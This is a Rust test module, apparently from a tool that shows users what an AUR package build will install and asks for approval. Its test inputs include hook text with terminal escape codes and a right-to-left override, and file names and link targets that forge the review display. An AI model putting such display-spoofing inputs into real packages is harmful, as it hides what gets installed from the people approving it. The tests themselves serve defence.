            for line in &lines {
                let text = within(&review_of(line), Some(columns));
                let content: Vec<&str> = text.lines().skip_while(|l| *l != "--> PKGBUILD").skip(1).collect();
                let content: Vec<&str> = content.into_iter().take_while(|l| l.starts_with(GUTTER)).collect();
                for row in &content {
                    let wide: usize = row.chars().map(drawn).sum();
                    assert!(wide <= columns, "{wide} of {columns}: {row}");
                }
                assert_eq!(content.iter().map(|row| &row[GUTTER.len()..]).collect::<String>(), *line);
            }
            let text = within(&review_of(&"\tx".repeat(60)), Some(columns));
            assert!(!text.contains('\t') && text.contains("\n  |         x"), "{text}");
            assert!(text.lines().all(|l| l.chars().count() <= columns), "{text}");
        }
        for (reported, columns) in [(None, 80), (Some(0), 80), (Some(3), 20), (Some(132), 132)] {
            assert_eq!(super::columns(reported), columns);
        }
    }

    #[test]
    fn what_is_piped_is_not_wrapped() {
        let long = format!("\t{}漢", "x".repeat(500));
        let r = review_of(&long);
        assert_eq!(within(&r, None), r.to_string());
        assert!(within(&r, None).contains(&format!("\n{GUTTER}{long}\n")));
    }

    fn hook(path: &str, text: &str) -> Unseen {
        let item = UnseenItem {
            path: path.into(),
            why: "pacman runs it".into(),
            mode: "0644".into(),
            owner: "root:root (0:0)".into(),
            size: text.len() as u64,
            sha256: NUL.into(),
            link: None,
            text: Some(text.into()),
            files: None,
            shown: false,
        };
        let file = "aur-packed-0123456789abcdef-foo-1-1-any.pkg.tar.zst".into();
        Unseen { package: "foo".into(), version: "1-1".into(), file, hash: "sha256-x".into(), items: vec![item] }
    }

    #[test]
    fn what_a_build_made_is_shown_like_the_files_of_the_review() {
        let own = |shown: &dyn fmt::Display, columns: Option<usize>| -> Vec<String> {
            within(shown, columns).lines().filter(|l| !l.starts_with(GUTTER)).map(str::to_string).collect()
        };
        let built = |path: &str, text: &str| Built::of(hook(path, text)).unwrap();
        const HOOK: &str = "/usr/share/libalpm/hooks/a.hook";
        let text = built(HOOK, "Exec = a\u{1b}[2K\u{202e}\n\n(mode 0000, owner b)").to_string();
        assert!(
            text.contains("--> /usr/share/libalpm/hooks/a.hook\n(pacman runs it)\n  | Exec = a\\u{1b}[2K\\u{202e}\n")
        );
        assert!(text.contains("\n  | \n  | (mode 0000, owner b)\n(mode 0644, owner root:root (0:0))\n"), "{text}");
        let honest = own(&built(HOOK, "true"), Some(80));
        assert_eq!(honest.len(), 4, "{honest:?}");
        let mut shown = hook(HOOK, "true");
        shown.items[0].shown = true;
        assert_eq!(
            own(&Built::of(shown).unwrap(), Some(200))[3],
            "(what it says was among the files of the review, and that it goes here was not)"
        );
        let forged = format!("{}{}", "x".repeat(80 - GUTTER.len()), honest.join("\n"));
        assert_eq!(own(&built(HOOK, &forged), Some(80)), honest);
        assert_eq!(
            own(&built("/a (as it was)\n--> b.hook", ""), None)[1],
            "--> /a\\u{20}(as\\u{20}it\\u{20}was)\\u{a}-->\\u{20}b.hook"
        );

        let mut setuid = hook("/usr/bin/foo", "");
        (setuid.items[0].text, setuid.items[0].size, setuid.items[0].mode) = (None, 5, "4755".into());
        let text = Built::of(setuid).unwrap().to_string();
        let named = format!(
            "--> /usr/bin/foo\n(pacman runs it)\n(5 bytes, sha256 {NUL})\n(mode 4755, owner root:root (0:0))\n"
        );
        assert!(text.ends_with(&named), "{text}");
        let mut link = hook("/etc/a", "");
        (link.items[0].text, link.items[0].link) = (None, Some("b\n--> c".into()));
        assert!(Built::of(link.clone()).unwrap().to_string().contains("\n(a link to b\\u{a}-->\\u{20}c)\n"));
        link.items[0].text = Some("[Service]\n--> d".into());
        let text = Built::of(link).unwrap().to_string();
        assert!(text.contains("c, which says this)\n  | [Service]\n  | --> d\n(mode"), "{text}");
        let list = |lines: usize| {
            let mut dir = hook("/opt/foo/", &"0644 a\n".repeat(lines));
            dir.items[0].files = Some(lines as u64);
            Built::of(dir).unwrap().to_string()
        };
        assert!(!list(LISTED).contains("more lines"));
        let text = list(LISTED + 5);
        assert_eq!(text.lines().filter(|l| *l == "  | 0644 a").count(), LISTED);
        let end = format!("a\n(and 5 more lines, which --json has)\n(25 files of 175 bytes, sha256 {NUL})\n(mode");
        assert!(text.contains(&end), "{text}");
    }

    #[test]
    fn what_a_build_made_needs_a_yes_here_or_its_name() {
        let made = hook("/usr/share/libalpm/hooks/a.hook", "Exec = a\u{1b}[2K");
        let asked = Mutex::new(String::new());
        let says = |yes: bool| {
            let asked = &asked;
            move |question: &str| {
                *asked.lock().unwrap() = question.to_string();
                Ok(yes)
            }
        };
        agreed_to(&made, &[], Some(&says(true))).unwrap();
        let question = asked.lock().unwrap().clone();
        assert!(
            question.contains("\n  | Exec = a\\u{1b}[2K\n") && question.ends_with("Install it? [y/N] "),
            "{question}"
        );
        assert!(agreed_to(&made, &[], Some(&says(false))).unwrap_err().to_string().contains("not agreed to"));

        let refused = |names: &[String]| {
            let err = agreed_to(&made, names, None).unwrap_err().context("foo is built and not installed");
            assert_eq!(code(&err).as_deref(), Some("built"));
            assert!(format!("{err:#}").contains("it brings /usr/share/libalpm/hooks/a.hook: able to"));
        };
        refused(&[]);
        let mut many = made.clone();
        many.items = (0..12).map(|n| UnseenItem { path: format!("/etc/{n}"), ..made.items[0].clone() }).collect();
        let err = agreed_to(&many, &[], None).unwrap_err().to_string();
        assert!(err.contains("/etc/9, and 2 more: able to") && !err.contains("/etc/10"), "{err}");
        refused(&[hook("/usr/share/libalpm/hooks/a.hook", "Exec = b").id().unwrap()]);
        agreed_to(&made, &[made.id().unwrap()], None).unwrap();
        assert_eq!(code(&NeedsBuilt::elsewhere().into()).as_deref(), Some("built"));
        assert_eq!(code(&NeedsReview("x".into()).into()).as_deref(), Some("review"));
        assert_eq!(code(&anyhow::anyhow!("x")), None);
    }

    #[test]
    fn a_review_has_what_was_built_and_the_name_that_agrees_to_it() {
        let root = tempfile::tempdir().unwrap();
        let paths = Paths::new(root.path().into(), root.path().join("home"));
        let builds = [build("foo", 'a', "x")];
        let made = hook("/usr/share/libalpm/hooks/a.hook", "Exec = a\u{1b}[2K");
        let id: String = builds[0]
            .locked
            .hash
            .trim_start_matches("sha256-")
            .chars()
            .filter(char::is_ascii_alphanumeric)
            .take(16)
            .collect();
        let made = Unseen { file: format!("aur-packed-{id}-foo-1-1-any.pkg.tar.zst"), ..made };
        let cache = paths.system("/var/cache/fspec/pkgs");
        std::fs::create_dir_all(&cache).unwrap();
        let mut r = review_of("x");
        r.add_built(&paths, &builds).unwrap();
        assert_eq!(serde_json::to_value(&r).unwrap()["packages"][0]["built"], serde_json::json!([]));
        std::fs::write(cache.join(&made.file), "").unwrap();
        std::fs::write(cache.join(format!("{}.asked", made.file)), serde_json::to_vec(&made).unwrap()).unwrap();
        std::fs::write(cache.join("aur-packed-aaaaaaaaaaaaaaaa-bar-1-1-any.pkg.tar.zst.asked"), "of another build")
            .unwrap();
        r.add_built(&paths, &builds).unwrap();
        let json = r.json().unwrap();
        assert!(!json.contains(acts), "{json:?}");
        let built = &serde_json::from_str::<serde_json::Value>(&json).unwrap()["packages"][0]["built"];
        assert_eq!(built.as_array().unwrap().len(), 1);
        assert_eq!(built[0]["items"][0]["path"], "/usr/share/libalpm/hooks/a.hook");
        assert_eq!(built[0]["items"][0]["text"], "Exec = a\u{1b}[2K");
        let name = built[0]["approve"].as_str().unwrap().to_string();
        agreed_to(&made, std::slice::from_ref(&name), None).unwrap();
        let text = r.to_string();
        assert!(text.contains("\n  | Exec = a\\u{1b}[2K\n") && text.contains(&format!("\nBuilt {name}\n")), "{text}");

        approve_built(std::slice::from_ref(&name));
        assert_eq!(built_args().collect::<Vec<_>>(), ["--approve-built", name.as_str()]);
        let entry = super::super::entry("aur:foo", "2026-01-01").unwrap();
        let change = super::super::Change { entry, edit: Edit::Install, approval: Approval::None };
        assert_eq!(
            change.args(),
            ["install", "aur:foo", "--approve-built", name.as_str()],
            "a detached one has it too"
        );
        let made = |text: &str| hook("/usr/share/libalpm/hooks/a.hook", text);
        assert!(agree(&made("Exec = b")).unwrap_err().is::<NeedsBuilt>());
    }

    #[test]
    fn a_locked_commit_that_cannot_be_read_is_no_new_package() {
        let held = Held::from([("foo".to_string(), ["b".repeat(40)].into())]);
        let err = shown(
            "aur:foo".into(),
            "sha256-1".into(),
            true,
            true,
            &[build("foo", 'a', "x")],
            &held,
            &MapFetch::default(),
        );
        assert!(format!("{:#}", err.unwrap_err()).contains("was built from before"));
    }

    /// A terminal, by the end a program has and the end of who types.
    fn terminal() -> (std::fs::File, std::fs::File) {
        use std::os::fd::FromRawFd;
        let (mut keys, mut program) = (0, 0);
        let none = std::ptr::null_mut();
        // SAFETY: openpty writes both descriptors, which are owned by the files from here on, and takes no other argument.
        unsafe {
            assert_eq!(libc::openpty(&mut keys, &mut program, none, none.cast(), none.cast()), 0);
            (std::fs::File::from_raw_fd(program), std::fs::File::from_raw_fd(keys))
        }
    }

    /// Someone who types `says` only once an answer is read.
    struct Asked<'a> {
        program: &'a std::fs::File,
        keys: &'a std::fs::File,
        says: Option<&'a str>,
    }

    impl std::io::Read for Asked<'_> {
        fn read(&mut self, into: &mut [u8]) -> std::io::Result<usize> {
            if let Some(says) = self.says.take() {
                self.keys.write_all(says.as_bytes())?;
            }
            self.program.read(into)
        }
    }

    #[test]
    fn what_was_typed_before_the_question_does_not_answer_it() {
        for (ahead, says, yes) in
            [("y\n", "n\n", false), ("n\ny\n", "y\n", true), ("y", "\n", false), ("", "y\n", true)]
        {
            let (program, keys) = terminal();
            (&keys).write_all(ahead.as_bytes()).unwrap();
            if ahead.ends_with('\n') {
                // The kernel hands it over a little later, and could do that behind the question.
                let mut there = libc::pollfd { fd: program.as_raw_fd(), events: libc::POLLIN, revents: 0 };
                // SAFETY: poll gets the one descriptor it is told of.
                assert_eq!(unsafe { libc::poll(&mut there, 1, 10_000) }, 1);
            } else {
                std::thread::sleep(std::time::Duration::from_millis(200));
            }
            let from = std::io::BufReader::new(Asked { program: &program, keys: &keys, says: Some(says) });
            assert_eq!(answered("", &program, from).unwrap(), yes, "{ahead:?} and then {says:?}");
        }
    }
}
